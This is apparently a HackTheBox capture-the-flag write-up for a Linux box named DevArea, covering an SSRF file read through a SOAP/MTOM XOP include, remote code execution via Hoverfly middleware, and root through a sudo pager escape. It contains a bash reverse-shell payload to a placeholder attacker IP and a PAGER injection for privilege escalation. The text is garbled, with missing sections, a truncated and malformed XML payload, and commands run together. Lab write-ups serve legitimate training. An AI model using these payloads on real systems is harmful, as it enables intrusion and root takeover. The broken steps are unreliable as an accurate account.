# 🖥️ HackTheBox Write-Up: DevArea

## 📋 Machine Overview
| Attribute | Details |
|-----------|---------|
| **Name** | DevArea |
| **OS** | Linux |
| **Difficulty** | Medium |
| **Points** | 30 |
| **Tags** | SOAP, SSRF, MTOM, JWT, RCE, Sudo Misconfiguration, GTFOBins |

> 🔐 **Disclaimer:** This write-up is for educational and skill-development purposes only. All exploitation was performed in an authorized, isolated environment per HackTheBox's rules of engagement. Flags have been redacted.

---

## 🔍 Phase 1: Reconnaissance & Enumeration
ftp devarea.htb
> anonymous
> cd pub/
> get employee-service.jar
### 1.1 Port Scanning
```bash
nmap -sV -sC -p- -oA nmap/devarea devarea.htb
curl -X POST http://devarea.htb:8080/employeeservice \
  -H "Content-Type: application/soap+xml" \<soap:Envelope xmlns:soap="http://www.w3.org/2003/05/soap-envelope"
               xmlns:dev="http://devarea.htb/"
               xmlns:xop="http://www.w3.org/2004/08/xop/include">


    <dev:submitReport>
      <content>
        <xop:Include href="file://
      </content>
    </dev:submitReport>
  </soap:Body>
</soap:Envelope>
  -d @payload.xml

ExecStart=/usr/bin/hoverfly -auth -username=hoverfly_admin -password=[REDACTED]


curl -X PUT http://devarea.htb:8888/api/v2/hoverfly/middleware \
  -H "Authorization: Bearer <JWT_TOKEN>" \
  -H "Content-Type: application/json" \
  -d '{
    "binary": "bash",
    "script": "bash -i >& /dev/tcp/<ATTACKER_IP>/4444 0>&1"
  }'

$ whoami
dev_ryan
$ cat /home/dev_ryan/user.txt
[USER_FLAG]



$ sudo -l
Matching Defaults entries for dev_ryan on devarea:
    env_keep+=PAGER
User dev_ryan may run the following commands on devarea:
    (root) /opt/syswatch/syswatch.sh



$ sudo /opt/syswatch/syswatch.sh
# Terminal drops into `less` pager interface
# Type exactly:
!/bin/sh



# whoami
root
# cat /root/root.txt
[ROOT_FLAG]


sudo PAGER="/bin/sh -c '/bin/bash -p'" /opt/syswatch/syswatch.sh









Author: [00xkarim]
Platform: HackTheBox
Write-Up Date: April 2026
Tools Used: Nmap, Burp Suite, JADX, curl, GTFOBins, LinPEAS











